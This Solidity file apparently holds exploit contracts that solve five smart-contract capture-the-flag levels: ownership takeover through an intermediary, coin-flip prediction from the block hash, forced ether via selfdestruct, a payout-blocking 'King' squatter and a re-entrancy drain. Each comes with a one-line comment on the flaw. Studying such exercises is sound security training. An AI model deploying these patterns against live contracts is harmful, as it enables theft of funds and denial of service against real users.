// SPDX-License-Identifier: MIT
pragma solidity 0.8.39;

interface ITelephone {
    function changeOwner(address owner) external;
}

/// Telephone: a contract in the middle, so the one who calls isn't the one who signed.
contract Middleman {
    constructor(ITelephone level) {
        level.changeOwner(msg.sender);
    }
}

interface ICoinFlip {
    function flip(bool guess) external returns (bool);
}

/// Coin Flip: the coin is the first bit of the last block's hash, and I can read that hash too.
contract Guesser {
    function guess(ICoinFlip level) external {
        level.flip(uint256(blockhash(block.number - 1)) >> 255 == 1);
    }
}

/// Force: a contract that ends itself can choose who gets its ether, and nobody can refuse.
contract Push {
    constructor(address payable level) payable {
        selfdestruct(level);
    }
}

/// King: buys the crown and has no receive function, so paying it out always fails.
contract Squatter {
    constructor(address level) payable {
        (bool ok,) = level.call{value: msg.value}("");
        require(ok, "no crown");
    }
}

interface IReentrance {
    function donate(address to) external payable;
    function withdraw(uint256 amount) external;
}

/// Re-entrancy: asks for the next payment while the last one is still running.
contract Thief {
    function rob(IReentrance level) external payable {
        level.donate{value: msg.value}(address(this));
        level.withdraw(msg.value);
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "send failed");
    }

    receive() external payable {
        if (msg.sender.balance >= msg.value) IReentrance(msg.sender).withdraw(msg.value);
    }
}
